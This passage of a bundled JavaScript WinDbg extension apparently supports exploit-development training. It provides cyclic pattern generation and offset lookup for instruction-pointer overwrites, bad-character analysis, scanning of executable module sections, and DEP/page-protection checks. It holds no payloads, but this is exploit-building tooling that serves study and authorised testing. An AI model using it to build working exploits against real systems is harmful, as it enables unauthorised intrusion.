"use strict";
var osed_bundle = (() => {
  var __defProp = Object.defineProperty;
  var __defProps = Object.defineProperties;
  var __getOwnPropDesc = Object.getOwnPropertyDescriptor;
  var __getOwnPropDescs = Object.getOwnPropertyDescriptors;
  var __getOwnPropNames = Object.getOwnPropertyNames;
  var __getOwnPropSymbols = Object.getOwnPropertySymbols;
  var __hasOwnProp = Object.prototype.hasOwnProperty;
  var __propIsEnum = Object.prototype.propertyIsEnumerable;
  var __defNormalProp = (obj, key2, value) => key2 in obj ? __defProp(obj, key2, { enumerable: true, configurable: true, writable: true, value }) : obj[key2] = value;
  var __spreadValues = (a, b) => {
    for (var prop in b || (b = {}))
      if (__hasOwnProp.call(b, prop))
        __defNormalProp(a, prop, b[prop]);
    if (__getOwnPropSymbols)
      for (var prop of __getOwnPropSymbols(b)) {
        if (__propIsEnum.call(b, prop))
          __defNormalProp(a, prop, b[prop]);
      }
    return a;
  };
  var __spreadProps = (a, b) => __defProps(a, __getOwnPropDescs(b));
  var __objRest = (source, exclude) => {
    var target = {};
    for (var prop in source)
      if (__hasOwnProp.call(source, prop) && exclude.indexOf(prop) < 0)
        target[prop] = source[prop];
    if (source != null && __getOwnPropSymbols)
      for (var prop of __getOwnPropSymbols(source)) {
        if (exclude.indexOf(prop) < 0 && __propIsEnum.call(source, prop))
          target[prop] = source[prop];
      }
    return target;
  };
  var __export = (target, all) => {
    for (var name in all)
      __defProp(target, name, { get: all[name], enumerable: true });
  };
  var __copyProps = (to, from, except, desc) => {
    if (from && typeof from === "object" || typeof from === "function") {
      for (let key2 of __getOwnPropNames(from))
        if (!__hasOwnProp.call(to, key2) && key2 !== except)
          __defProp(to, key2, { get: () => from[key2], enumerable: !(desc = __getOwnPropDesc(from, key2)) || desc.enumerable });
    }
    return to;
  };
  var __toCommonJS = (mod) => __copyProps(__defProp({}, "__esModule", { value: true }), mod);

  // src/index.ts
  var index_exports = {};
  __export(index_exports, {
    initializeScript: () => initializeScript,
    normalizeInvocation: () => normalizeInvocation
  });

  // src/core/validation.ts
  function kindOf(value) {
    if (Array.isArray(value)) {
      return "array";
    }
    if (value === null) {
      return "object";
    }
    return typeof value;
  }
  function validateOptions(options, schema) {
    const errors = [];
    const warnings = [];
    if (typeof options !== "object" || options === null || Array.isArray(options)) {
      return {
        success: false,
        errors: [{ path: "$", message: "Options must be an object." }],
        warnings
      };
    }
    const input = options;
    const normalized = {};
    for (const key2 of Object.keys(input)) {
      if (!(key2 in schema)) {
        errors.push({ path: key2, message: "Unknown option key." });
      }
    }
    for (const [key2, rules] of Object.entries(schema)) {
      const value = input[key2];
      if (value === void 0) {
        if (rules.default !== void 0) {
          normalized[key2] = rules.default;
        } else if (rules.required) {
          errors.push({ path: key2, message: "Missing required option." });
        }
        continue;
      }
      const expectedTypes = Array.isArray(rules.type) ? rules.type : [rules.type];
      const actual = kindOf(value);
      if (!expectedTypes.includes(actual)) {
        errors.push({ path: key2, message: `Expected ${expectedTypes.join(" | ")}.` });
        continue;
      }
      if (rules.enum && typeof value === "string" && !rules.enum.includes(value)) {
        errors.push({ path: key2, message: `Expected one of: ${rules.enum.join(", ")}.` });
        continue;
      }
      if (typeof value === "number") {
        if (!Number.isFinite(value) || !Number.isInteger(value)) {
          errors.push({ path: key2, message: "Expected finite integer." });
          continue;
        }
        if (rules.min !== void 0 && value < rules.min) {
          errors.push({ path: key2, message: `Must be >= ${rules.min}.` });
          continue;
        }
        if (rules.max !== void 0 && value > rules.max) {
          normalized[key2] = rules.max;
          warnings.push(`${key2} clamped to ${rules.max}.`);
          continue;
        }
      }
      if (Array.isArray(value) && rules.elementType) {
        const invalid = value.find((entry) => typeof entry !== rules.elementType);
        if (invalid !== void 0) {
          errors.push({ path: key2, message: `Array entries must be ${rules.elementType}.` });
          continue;
        }
      }
      normalized[key2] = value;
    }
    if (errors.length > 0) {
      return { success: false, errors, warnings };
    }
    return {
      success: true,
      value: normalized,
      errors: [],
      warnings
    };
  }
  function normalizeAddress(value) {
    if (typeof value === "number") {
      if (!Number.isFinite(value) || !Number.isInteger(value) || value < 0) {
        throw new Error("Address number must be a non-negative integer.");
      }
      return BigInt(value);
    }
    if (typeof value === "string") {
      const trimmed = value.trim();
      if (!/^0x[0-9a-fA-F]+$/.test(trimmed) && !/^[0-9a-fA-F]+$/.test(trimmed)) {
        throw new Error("Address strings must be hex only (e.g. 0x625011AF).");
      }
      if (/^[0-9]+$/.test(trimmed)) {
        throw new Error("Decimal address strings are not allowed.");
      }
      const hex4 = trimmed.startsWith("0x") ? trimmed : `0x${trimmed}`;
      return BigInt(hex4);
    }
    throw new Error("Address must be a number or hex string.");
  }
  function normalizeByteArray(values) {
    const invalid = values.find((value) => !Number.isInteger(value) || value < 0 || value > 255);
    if (invalid !== void 0) {
      throw new Error("Byte arrays must contain integers in range 0x00..0xFF.");
    }
    const sorted = [...values].sort((a, b) => a - b);
    const unique2 = [];
    for (const value of sorted) {
      if (unique2.length === 0 || unique2[unique2.length - 1] !== value) {
        unique2.push(value);
      }
    }
    if (unique2.length !== values.length) {
      return {
        values: unique2,
        warning: "Duplicate exclude bytes were removed during normalization."
      };
    }
    return { values: unique2 };
  }

  // src/core/registry.ts
  var CommandRegistry = class {
    constructor() {
      this.commands = /* @__PURE__ */ new Map();
    }
    register(command2) {
      if (!/^[A-Za-z_][A-Za-z0-9_]*$/.test(command2.name)) {
        throw new Error(`Invalid command name '${command2.name}'.`);
      }
      this.commands.set(command2.name, command2);
    }
    getAll() {
      return [...this.commands.values()].sort((a, b) => a.name.localeCompare(b.name));
    }
    get(name) {
      return this.commands.get(name);
    }
    clear() {
      this.commands.clear();
    }
    setReloader(reloader) {
      this.reloader = reloader;
    }
    reload() {
      if (!this.reloader) {
        return this.failure("reload", {}, "Reload hook is not configured.");
      }
      this.clear();
      this.reloader();
      return {
        command: "reload",
        args: {},
        success: true,
        findings: [{ commandCount: this.getAll().length }],
        warnings: [],
        errors: []
      };
    }
    execute(name, options) {
      const command2 = this.commands.get(name);
      if (!command2) {
        return this.failure(name, {}, `Unknown command '${name}'.`);
      }
      const checked = validateOptions(options != null ? options : {}, command2.schema);
      if (!checked.success || !checked.value) {
        const errors = checked.errors.map((issue) => `${issue.path}: ${issue.message}`);
        return {
          command: name,
          args: {},
          success: false,
          findings: [],
          warnings: checked.warnings,
          errors,
          schema: command2.schema
        };
      }
      try {
        const result3 = command2.execute(checked.value);
        result3.warnings = [...checked.warnings, ...result3.warnings];
        return result3;
      } catch (caught) {
        const message = caught instanceof Error ? caught.message : String(caught);
        return this.failure(name, checked.value, message);
      }
    }
    failure(name, args, message) {
      return {
        command: name,
        args,
        success: false,
        findings: [],
        warnings: [],
        errors: [message]
      };
    }
  };

  // src/core/output.ts
  function write(line = "") {
    host.diagnostics.debugLog(`${line}
`);
  }
  function pad(value, width) {
    return value.length >= width ? value : `${value}${" ".repeat(width - value.length)}`;
  }
  function stripDml(value) {
    return value.replace(/<link\b[^>]*>(.*?)<\/link>/gi, "$1").replace(/&lt;/gi, "<").replace(/&gt;/gi, ">").replace(/&quot;/gi, '"').replace(/&amp;/gi, "&");
  }
  function visibleLength(value) {
    return stripDml(value).length;
  }
  function print(message) {
    write(message);
  }
  function section(title) {
    write();
    write(`=== ${title} ===`);
  }
  function info(message) {
    write(`[+] ${message}`);
  }
  function warn(message) {
    write(`[!] ${message}`);
  }
  function error(message) {
    write(`[-] ${message}`);
  }
  function whyItMatters(line) {
    write(`Why this matters for exploitation: ${line}`);
  }
  function formatAddress(address, pointerSize) {
    const width = pointerSize === 8 ? 16 : 8;
    return `0x${address.toString(16).toUpperCase().padStart(width, "0")}`;
  }
  function formatHexByte(byte) {
    return `0x${(byte & 255).toString(16).toUpperCase().padStart(2, "0")}`;
  }
  function table(columns, rows) {
    const hasVisibleValues = rows.some(
      (row) => columns.some((column) => {
        const value = row[column.key];
        return value !== void 0 && value !== "";
      })
    );
    if (rows.length === 0 || !hasVisibleValues) {
      return;
    }
    const widths = columns.map((column) => {
      var _a;
      const maxValueWidth = rows.reduce((max, row) => {
        var _a2;
        const value = (_a2 = row[column.key]) != null ? _a2 : "";
        return Math.max(max, visibleLength(value));
      }, 0);
      return Math.max((_a = column.width) != null ? _a : 0, column.header.length, maxValueWidth);
    });
    const render = (values) => values.map((value, i) => pad(stripDml(value), widths[i])).join("  ");
    write(render(columns.map((column) => column.header)));
    write(render(widths.map((width) => "-".repeat(width))));
    for (const row of rows) {
      write(render(columns.map((column) => {
        var _a;
        return (_a = row[column.key]) != null ? _a : "";
      })));
    }
  }

  // src/logic/pattern_logic.ts
  var UPPER = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
  var LOWER = "abcdefghijklmnopqrstuvwxyz";
  var DIGITS = "0123456789";
  var MSF_MAX_LENGTH = 20280;
  function generateMsfPattern(length) {
    const chunks = [];
    for (const a of UPPER) {
      for (const b of LOWER) {
        for (const c of DIGITS) {
          chunks.push(`${a}${b}${c}`);
        }
      }
    }
    return chunks.join("").slice(0, length);
  }
  function deBruijn(alphabet, order) {
    const k = alphabet.length;
    const a = new Array(k * order).fill(0);
    const result3 = [];
    function db(t, p) {
      if (t > order) {
        if (order % p === 0) {
          for (let i = 1; i <= p; i += 1) {
            result3.push(a[i]);
          }
        }
        return;
      }
      a[t] = a[t - p];
      db(t + 1, p);
      for (let j = a[t - p] + 1; j < k; j += 1) {
        a[t] = j;
        db(t + 1, t);
      }
    }
    db(1, 1);
    return result3.map((index) => alphabet[index]).join("");
  }
  function generateCyclicPattern(length) {
    const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    const sequence = deBruijn(alphabet, 3);
    if (length > sequence.length) {
      throw new Error(
        `Cyclic pattern length ${length} exceeds the maximum unique-window length ${sequence.length}. Use a smaller length or the "msf" pattern type.`
      );
    }
    return sequence.slice(0, length);
  }
  function decodeOffsetNeedle(value) {
    if (typeof value === "number") {
      if (!Number.isInteger(value) || value < 0 || value > 4294967295) {
        throw new Error("Numeric pattern_offset value must be a 32-bit unsigned integer.");
      }
      const bytes = [
        value & 255,
        value >>> 8 & 255,
        value >>> 16 & 255,
        value >>> 24 & 255
      ];
      return String.fromCharCode(...bytes);
    }
    if (!/^(0x)?[0-9a-fA-F]+$/.test(value)) {
      throw new Error("String pattern_offset value must be raw hex only.");
    }
    const hex4 = value.startsWith("0x") ? value.slice(2) : value;
    if (hex4.length % 2 !== 0) {
      throw new Error("Hex string length must be even.");
    }
    const chars = [];
    for (let i = 0; i < hex4.length; i += 2) {
      chars.push(parseInt(hex4.slice(i, i + 2), 16));
    }
    return String.fromCharCode(...chars.reverse());
  }

  // src/commands/pattern.ts
  function success(command2, args, findings) {
    return { command: command2, args, success: true, findings, warnings: [], errors: [] };
  }
  function createPatternCommands() {
    const patternCreate = {
      name: "pattern_create",
      description: "Generate cyclic pattern strings.",
      usage: "dx @$osed().pattern_create(length, type?)",
      examples: [
        'dx @$osed().pattern_create(300, "msf")',
        'dx @$osed().pattern_create(800, "cyclic")'
      ],
      schema: {
        length: { type: "number", required: true, min: 1, max: 1e5 },
        type: { type: "string", enum: ["msf", "cyclic"], default: "msf" }
      },
      execute(options) {
        const length = options.length;
        const type = options.type;
        if (type === "msf" && length > MSF_MAX_LENGTH) {
          throw new Error(`MSF pattern max length is ${MSF_MAX_LENGTH}.`);
        }
        const pattern = type === "msf" ? generateMsfPattern(length) : generateCyclicPattern(length);
        section("Pattern Create");
        info(`Format: ${type}`);
        info(`Length: ${length}`);
        print(pattern);
        whyItMatters("Reliable offset discovery is the foundation of controlled EIP/RIP overwrite.");
        return success("pattern_create", options, [{ type, length, pattern }]);
      }
    };
    const patternOffset = {
      name: "pattern_offset",
      description: "Locate value offset inside a generated pattern.",
      usage: "dx @$osed().pattern_offset(value, type?)",
      examples: [
        'dx @$osed().pattern_offset(0x39654138, "msf")',
        'dx @$osed().pattern_offset("41326341", "cyclic")'
      ],
      schema: {
        value: { type: ["number", "string"], required: true },
        type: { type: "string", enum: ["msf", "cyclic"], default: "msf" }
      },
      execute(options) {
        const raw = options.value;
        if (typeof raw !== "number" && typeof raw !== "string") {
          throw new Error("pattern_offset.value must be number or hex string.");
        }
        const needle = decodeOffsetNeedle(raw);
        const type = options.type;
        const pattern = type === "msf" ? generateMsfPattern(MSF_MAX_LENGTH) : generateCyclicPattern(1e5);
        const offset = pattern.indexOf(needle);
        section("Pattern Offset");
        info(`Format: ${type}`);
        info(`Needle: ${needle}`);
        if (offset < 0) {
          error("Needle not found in selected pattern.");
        } else {
          info(`Offset: ${offset}`);
        }
        whyItMatters("Exact offset maps crash control to payload layout and exploit reliability.");
        return success("pattern_offset", options, [{ needle, offset }]);
      }
    };
    return [patternCreate, patternOffset];
  }

  // src/core/memory.ts
  function readMemory(address, length) {
    const attempts = [address];
    if (address >= BigInt(0) && address <= BigInt(Number.MAX_SAFE_INTEGER)) {
      attempts.push(Number(address));
    }
    let lastError;
    for (const attempt of attempts) {
      try {
        const values = host.memory.readMemoryValues(attempt, length, 1, false);
        return Uint8Array.from(values.map((value) => value & 255));
      } catch (error2) {
        lastError = error2;
      }
    }
    const suffix = lastError instanceof Error && lastError.message ? ` (${lastError.message})` : "";
    throw new Error(`Memory read failed at ${formatAddress(address, getPointerSize())}${suffix}.`);
  }
  function tryReadMemory(address, length) {
    try {
      return readMemory(address, length);
    } catch (_error) {
      return void 0;
    }
  }
  function readUint16LE(address) {
    const bytes = readMemory(address, 2);
    return bytes[0] | bytes[1] << 8;
  }
  function readUint32LE(address) {
    const bytes = readMemory(address, 4);
    return (bytes[0] | bytes[1] << 8 | bytes[2] << 16 | bytes[3] << 24) >>> 0;
  }
  function readUint64LE(address) {
    const bytes = readMemory(address, 8);
    let result3 = BigInt(0);
    for (let i = 0; i < 8; i += 1) {
      result3 |= BigInt(bytes[i]) << BigInt(i * 8);
    }
    return result3;
  }
  function readPointer(address, pointerSize) {
    return pointerSize === 8 ? readUint64LE(address) : BigInt(readUint32LE(address));
  }
  function executeDebuggerCommand(command2) {
    var _a, _b, _c, _d, _e, _f, _g;
    const hostAny = host;
    const exec = (_d = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.Utility) == null ? void 0 : _c.Control) == null ? void 0 : _d.ExecuteCommand;
    if (typeof exec !== "function") {
      throw new Error("WinDbg command execution is unavailable in this host.");
    }
    const control = (_g = (_f = (_e = hostAny.namespace) == null ? void 0 : _e.Debugger) == null ? void 0 : _f.Utility) == null ? void 0 : _g.Control;
    const result3 = exec.call(control, command2);
    if (Array.isArray(result3)) {
      return result3.map((line) => String(line));
    }
    if (result3 && typeof result3[Symbol.iterator] === "function") {
      try {
        return Array.from(result3).map((line) => String(line));
      } catch (_error) {
        return [];
      }
    }
    return [];
  }
  function parseProtectFromVprot(lines) {
    for (const line of lines) {
      const match = line.match(/^\s*Protect:\s+([0-9a-f`]+)\s+/i);
      if (match) {
        return Number(BigInt(`0x${match[1].replace(/`/g, "")}`) & BigInt(4294967295));
      }
    }
    return void 0;
  }
  function decodeProtectValue(value) {
    const protect = value & 255;
    switch (protect) {
      case 1:
        return { name: "PAGE_NOACCESS", executable: false, writable: false };
      case 2:
        return { name: "PAGE_READONLY", executable: false, writable: false };
      case 4:
        return { name: "PAGE_READWRITE", executable: false, writable: true };
      case 8:
        return { name: "PAGE_WRITECOPY", executable: false, writable: true };
      case 16:
        return { name: "PAGE_EXECUTE", executable: true, writable: false };
      case 32:
        return { name: "PAGE_EXECUTE_READ", executable: true, writable: false };
      case 64:
        return { name: "PAGE_EXECUTE_READWRITE", executable: true, writable: true };
      case 128:
        return { name: "PAGE_EXECUTE_WRITECOPY", executable: true, writable: true };
      default:
        return { name: `0x${protect.toString(16).toUpperCase().padStart(2, "0")}`, executable: false, writable: false };
    }
  }
  function queryStackProtection(sp, pointerSize) {
    try {
      const output = executeDebuggerCommand(`!vprot ${formatAddress(sp, pointerSize)}`);
      const protect = parseProtectFromVprot(output);
      if (protect === void 0) return void 0;
      const decoded = decodeProtectValue(protect);
      return __spreadProps(__spreadValues({
        protect
      }, decoded), {
        depEnforced: !decoded.executable
      });
    } catch (_error) {
      return void 0;
    }
  }
  function getPointerSize() {
    var _a;
    const process = host.currentProcess;
    const machine = ((_a = process == null ? void 0 : process.Machine) != null ? _a : "").toLowerCase();
    if ((process == null ? void 0 : process.Is64Bit) || machine.includes("x64") || machine.includes("amd64")) {
      return 8;
    }
    return 4;
  }

  // src/logic/badchars_logic.ts
  function expectedBytes(exclude) {
    const excluded = new Set(exclude.map((value) => value & 255));
    const result3 = [];
    for (let i = 0; i <= 255; i += 1) {
      if (!excluded.has(i)) {
        result3.push(i);
      }
    }
    return result3;
  }
  function hexByte(value) {
    return (value & 255).toString(16).padStart(2, "0");
  }
  function formatByteArray(bytes, format) {
    switch (format) {
      case "python":
        return `b"${bytes.map((value) => `\\x${hexByte(value)}`).join("")}"`;
      case "c":
        return `"${bytes.map((value) => `\\x${hexByte(value)}`).join("")}"`;
      case "hex":
      default:
        return bytes.map(hexByte).join(" ");
    }
  }
  function locateExpectedArray(window, expected, minRun = 8) {
    const expectedIndex = /* @__PURE__ */ new Map();
    for (let i = 0; i < expected.length; i += 1) {
      expectedIndex.set(expected[i], i);
    }
    for (let start = 0; start < window.length; start += 1) {
      const ei = expectedIndex.get(window[start]);
      if (ei === void 0) continue;
      let run = 0;
      for (let i = 0; start + i < window.length && ei + i < expected.length; i += 1) {
        if (window[start + i] !== expected[ei + i]) break;
        run += 1;
      }
      if (run >= minRun) {
        return { offset: start, expectedStart: ei, matchedRun: run };
      }
    }
    for (let start = 0; start < window.length; start += 1) {
      const ei = expectedIndex.get(window[start]);
      if (ei === void 0) continue;
      let e = ei;
      let o = start;
      let matched = 0;
      while (e < expected.length && o < window.length) {
        if (window[o] === expected[e]) {
          matched += 1;
          e += 1;
          o += 1;
        } else if (expected[e] < window[o]) {
          e += 1;
        } else {
          break;
        }
      }
      if (matched >= minRun) {
        return { offset: start, expectedStart: ei, matchedRun: matched };
      }
    }
    return void 0;
  }
  function compareBadchars(observed, expected) {
    const badChars = [];
    const mismatches = [];
    let e = 0;
    let o = 0;
    let survivorCount = 0;
    while (e < expected.length && o < observed.length) {
      if (observed[o] === expected[e]) {
        e += 1;
        o += 1;
        survivorCount += 1;
      } else if (e + 1 < expected.length && o + 1 < observed.length && observed[o + 1] === expected[e + 1]) {
        badChars.push(expected[e]);
        mismatches.push({ offset: e, expected: expected[e], observed: observed[o] });
        e += 1;
        o += 1;
      } else if (expected[e] < observed[o]) {
        badChars.push(expected[e]);
        mismatches.push({ offset: e, expected: expected[e], observed: -1 });
        e += 1;
      } else {
        break;
      }
    }
    return {
      badChars,
      mismatches,
      survivorCount,
      expectedConsumed: e
    };
  }
  function summarizeBadcharTest(exclude, expected, compared) {
    const excluded = [...new Set(exclude.map((value) => value & 255))].sort((a, b) => a - b);
    return {
      candidateCount: 256,
      excluded,
      testedCount: compared.expectedConsumed,
      survivedCount: compared.survivorCount,
      corrupted: [...new Set(compared.badChars)].sort((a, b) => a - b),
      untestedInThisTest: expected.slice(compared.expectedConsumed)
    };
  }

  // src/core/scan_engine.ts
  var IMAGE_SCN_MEM_EXECUTE = 536870912;
  function decodeAscii(bytes) {
    let result3 = "";
    for (const byte of bytes) {
      if (byte === 0) {
        break;
      }
      result3 += String.fromCharCode(byte);
    }
    return result3;
  }
  function parseBigIntString(value) {
    const text = value.trim();
    if (/^0x[0-9a-fA-F]+$/.test(text)) {
      return BigInt(text);
    }
    if (/^[0-9a-fA-F]+$/.test(text)) {
      return BigInt(`0x${text}`);
    }
    if (/^[0-9]+$/.test(text)) {
      return BigInt(text);
    }
    return BigInt(0);
  }
  function toBigInt(value) {
    if (typeof value === "bigint") {
      return value;
    }
    if (typeof value === "number") {
      return BigInt(Math.max(0, Math.trunc(value)));
    }
    if (typeof value === "string") {
      return parseBigIntString(value);
    }
    if (value && typeof value === "object") {
      const valueOf = value.valueOf;
      if (typeof valueOf === "function") {
        const resolved = valueOf.call(value);
        if (resolved !== value) {
          const parsed = toBigInt(resolved);
          if (parsed !== BigInt(0)) {
            return parsed;
          }
        }
      }
      const asString = value.toString;
      if (typeof asString === "function") {
        return parseBigIntString(asString.call(value));
      }
    }
    return BigInt(0);
  }
  function asArray(value) {
    if (Array.isArray(value)) {
      return value;
    }
    if (value && typeof value[Symbol.iterator] === "function") {
      try {
        return Array.from(value);
      } catch (_error) {
        return [];
      }
    }
    return [];
  }
  function getModules() {
    const process = host.currentProcess;
    const modules = asArray(process == null ? void 0 : process.Modules);
    return modules.map((entry) => {
      var _a, _b, _c, _d, _e, _f;
      const module = entry;
      const base = toBigInt((_b = (_a = module.BaseAddress) != null ? _a : module.Base) != null ? _b : module.Address);
      let size = toBigInt((_c = module.Size) != null ? _c : module.Length);
      const end = toBigInt(module.EndAddress);
      if (size === BigInt(0) && end > base) {
        size = end - base;
      }
      return {
        name: (_d = module.Name) != null ? _d : "<unknown>",
        path: (_f = (_e = module.Path) != null ? _e : module.Name) != null ? _f : "<unknown>",
        base,
        size
      };
    }).filter((module) => module.size > BigInt(0)).sort((a, b) => a.base < b.base ? -1 : 1);
  }
  function parseSections(module) {
    var _a;
    const sections = [];
    try {
      const mz = readUint16LE(module.base);
      if (mz !== 23117) {
        return sections;
      }
      const peOffset = readUint32LE(module.base + BigInt(60));
      const pe = module.base + BigInt(peOffset);
      const sig = readUint32LE(pe);
      if (sig !== 17744) {
        return sections;
      }
      const sectionCount = readUint16LE(pe + BigInt(6));
      const optionalHeaderSize = readUint16LE(pe + BigInt(20));
      const sectionTable = pe + BigInt(24) + BigInt(optionalHeaderSize);
      for (let i = 0; i < sectionCount; i += 1) {
        const entry = sectionTable + BigInt(i * 40);
        const nameBytes = (_a = tryReadMemory(entry, 8)) != null ? _a : new Uint8Array();
        const name = decodeAscii(nameBytes).replace(/\0+$/, "") || `.sec${i}`;
        const virtualSize = readUint32LE(entry + BigInt(8));
        const virtualAddress = readUint32LE(entry + BigInt(12));
        const characteristics = readUint32LE(entry + BigInt(36));
        const executable = (characteristics & IMAGE_SCN_MEM_EXECUTE) !== 0;
        if (virtualSize > 0) {
          sections.push({
            module,
            name,
            start: module.base + BigInt(virtualAddress),
            size: virtualSize,
            executable
          });
        }
      }
    } catch (_error) {
      return [];
    }
    return sections;
  }
  function matchesModuleFilter(module, filter) {
    if (!filter) {
      return true;
    }
    const needle = filter.toLowerCase();
    return module.name.toLowerCase().includes(needle) || module.path.toLowerCase().includes(needle);
  }
  function forEachSection(options) {
    const warnings = [];
    const sections = [];
    const matchingModules = getModules().filter((item) => matchesModuleFilter(item, options.module));
    if (matchingModules.length === 0) {
      warnings.push(
        options.module ? `No loaded modules matched '${options.module}'.` : "No loaded modules were available to scan."
      );
    }
    for (const module of matchingModules) {
      const parsed = parseSections(module);
      if (parsed.length === 0) {
        warnings.push(`Could not parse PE sections for module ${module.name}.`);
        continue;
      }
      for (const section2 of parsed) {
        if (!options.executableOnly || section2.executable) {
          sections.push(section2);
        }
      }
    }
    if (matchingModules.length > 0 && sections.length === 0 && warnings.length === 0) {
      warnings.push(
        options.executableOnly ? "Matched modules contained no executable PE sections." : "Matched modules contained no scannable PE sections."
      );
    }
    sections.sort((a, b) => a.start < b.start ? -1 : 1);
    return { sections, warnings };
  }
  function scanPattern(options, pattern) {
    const hits = [];
    const seenHits = /* @__PURE__ */ new Set();
    const warnings = [];
    const normalizedChunk = Math.max(4096, Math.min(16384, options.chunkSize));
    const normalizedMax = Math.min(options.maxResults, 5e3);
    const scope = forEachSection(__spreadProps(__spreadValues({}, options), {
      chunkSize: normalizedChunk,
      maxResults: normalizedMax
    }));
    for (const warning of scope.warnings) {
      warnings.push({ region: "module", message: warning });
    }
    let chunksRead = 0;
    let chunksSkipped = 0;
    for (const section2 of scope.sections) {
      for (let offset = 0; offset < section2.size; offset += normalizedChunk) {
        const chunkStart = section2.start + BigInt(offset);
        const remaining = section2.size - offset;
        const size = Math.max(0, Math.min(remaining, normalizedChunk + pattern.length - 1));
        if (size < pattern.length) {
          continue;
        }
        const bytes = tryReadMemory(chunkStart, size);
        if (!bytes) {
          chunksSkipped += 1;
          warnings.push({
            region: `${section2.module.name}:${section2.name}`,
            message: `Unreadable memory at chunk offset 0x${offset.toString(16).toUpperCase()}.`
          });
          continue;
        }
        chunksRead += 1;
        const last = bytes.length - pattern.length;
        for (let i = 0; i <= last; i += 1) {
          let matched = true;
          for (let j = 0; j < pattern.length; j += 1) {
            if (bytes[i + j] !== pattern[j]) {
              matched = false;
              break;
            }
          }
          if (matched) {
            const hit = chunkStart + BigInt(i);
            const hitKey = hit.toString();
            if (seenHits.has(hitKey)) {
              continue;
            }
            seenHits.add(hitKey);
            hits.push(hit);
            if (hits.length >= normalizedMax) {
              return {
                hits: hits.sort((a, b) => a < b ? -1 : 1),
                warnings,
                stats: {
                  sectionsScanned: scope.sections.length,
                  chunksRead,
                  chunksSkipped,
                  results: hits.length,
                  stoppedEarly: 1
                }
              };
            }
          }
        }
      }
    }
    return {
      hits: hits.sort((a, b) => a < b ? -1 : 1),
      warnings,
      stats: {
        sectionsScanned: scope.sections.length,
        chunksRead,
        chunksSkipped,
        results: hits.length,
        stoppedEarly: 0
      }
    };
  }

  // src/analysis/pattern_evidence.ts
  function analyzePatternEvidence(address, bytes, maxWindow = 32) {
    const text = String.fromCharCode(...bytes);
    for (const candidate of [
      { family: "msf", value: generateMsfPattern(20280) },
      { family: "cyclic", value: generateCyclicPattern(2e4) }
    ]) {
      for (let length = Math.min(bytes.length, maxWindow); length >= 8; length -= 1) {
        for (let offset = 0; offset <= text.length - length; offset += 1) {
          const patternOffset = candidate.value.indexOf(text.slice(offset, offset + length));
          if (patternOffset >= 0) return { address: address + BigInt(offset), patternFamily: candidate.family, matched: true, matchLength: length, patternOffset, confidence: 0.9, source: "sampled-memory" };
        }
      }
    }
    return { address, patternFamily: null, matched: false, matchLength: 0, patternOffset: null, confidence: 0, source: "sampled-memory" };
  }

  // src/analysis/memory.ts
  var PAGE_NOACCESS = 1;
  var PAGE_READONLY = 2;
  var PAGE_READWRITE = 4;
  var PAGE_WRITECOPY = 8;
  var PAGE_EXECUTE = 16;
  var PAGE_EXECUTE_READ = 32;
  var PAGE_EXECUTE_READWRITE = 64;
  var PAGE_EXECUTE_WRITECOPY = 128;
  var PAGE_GUARD = 256;
  var MEM_COMMIT = 4096;
  var MEM_RESERVE = 8192;
  var MEM_FREE = 65536;
  var MEM_PRIVATE = 131072;
  var MEM_MAPPED = 262144;
  var MEM_IMAGE = 16777216;
  function protectionBase(protection) {
    return protection & 255;
  }
  function formatAddressValue(value) {
    return `0x${value.toString(16).toUpperCase().padStart(16, "0")}`;
  }
  function serializeMemoryRegionEvidence(evidence) {
    return {
      address: formatAddressValue(evidence.address),
      baseAddress: evidence.baseAddress === void 0 ? void 0 : formatAddressValue(evidence.baseAddress),
      allocationBase: evidence.allocationBase === void 0 ? void 0 : formatAddressValue(evidence.allocationBase),
      regionSize: evidence.regionSize === void 0 ? void 0 : `0x${evidence.regionSize.toString(16).toUpperCase()}`,
      readable: evidence.readable,
      writable: evidence.writable,
      executable: evidence.executable,
      guarded: evidence.guarded,
      noAccess: evidence.noAccess,
      committed: evidence.committed,
      state: evidence.state,
      regionType: evidence.regionType,
      raw: __spreadValues({}, evidence.raw),
      source: evidence.source,
      warnings: [...evidence.warnings]
    };
  }
  function normalizeMemoryRegion(address, raw, source = "vprot") {
    const protection = raw.protection;
    const base = protection === void 0 ? void 0 : protectionBase(protection);
    const knownProtection = base !== void 0 && [
      PAGE_NOACCESS,
      PAGE_READONLY,
      PAGE_READWRITE,
      PAGE_WRITECOPY,
      PAGE_EXECUTE,
      PAGE_EXECUTE_READ,
      PAGE_EXECUTE_READWRITE,
      PAGE_EXECUTE_WRITECOPY
    ].includes(base);
    const readable = !knownProtection ? null : [PAGE_READONLY, PAGE_READWRITE, PAGE_WRITECOPY, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY].includes(base);
    const writable = !knownProtection ? null : [PAGE_READWRITE, PAGE_WRITECOPY, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY].includes(base);
    const executable = !knownProtection ? null : [PAGE_EXECUTE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY].includes(base);
    let regionType = "unknown";
    if (raw.type === MEM_IMAGE) regionType = "image";
    else if (raw.type === MEM_MAPPED) regionType = "mapped";
    else if (raw.type === MEM_PRIVATE) regionType = "private";
    const state = raw.state === MEM_COMMIT ? "commit" : raw.state === MEM_RESERVE ? "reserve" : raw.state === MEM_FREE ? "free" : "unknown";
    return {
      address,
      baseAddress: raw.baseAddress,
      allocationBase: raw.allocationBase,
      regionSize: raw.regionSize,
      readable,
      writable,
      executable,
      guarded: protection === void 0 ? null : (protection & PAGE_GUARD) !== 0,
      noAccess: !knownProtection ? null : base === PAGE_NOACCESS,
      committed: raw.state === void 0 ? null : raw.state === MEM_COMMIT,
      state,
      regionType,
      raw: {
        state: raw.state,
        protection: raw.protection,
        allocationProtection: raw.allocationProtection,
        type: raw.type
      },
      source,
      warnings: []
    };
  }
  function toArray(value) {
    if (Array.isArray(value)) return value;
    if (value && typeof value[Symbol.iterator] === "function") {
      try {
        return Array.from(value);
      } catch (_error) {
        return [];
      }
    }
    return [];
  }
  function parseHexValue(value) {
    const cleaned = value.replace(/`/g, "");
    return /^[0-9a-f]+$/i.test(cleaned) ? BigInt(`0x${cleaned}`) : void 0;
  }
  function parseVprot(lines) {
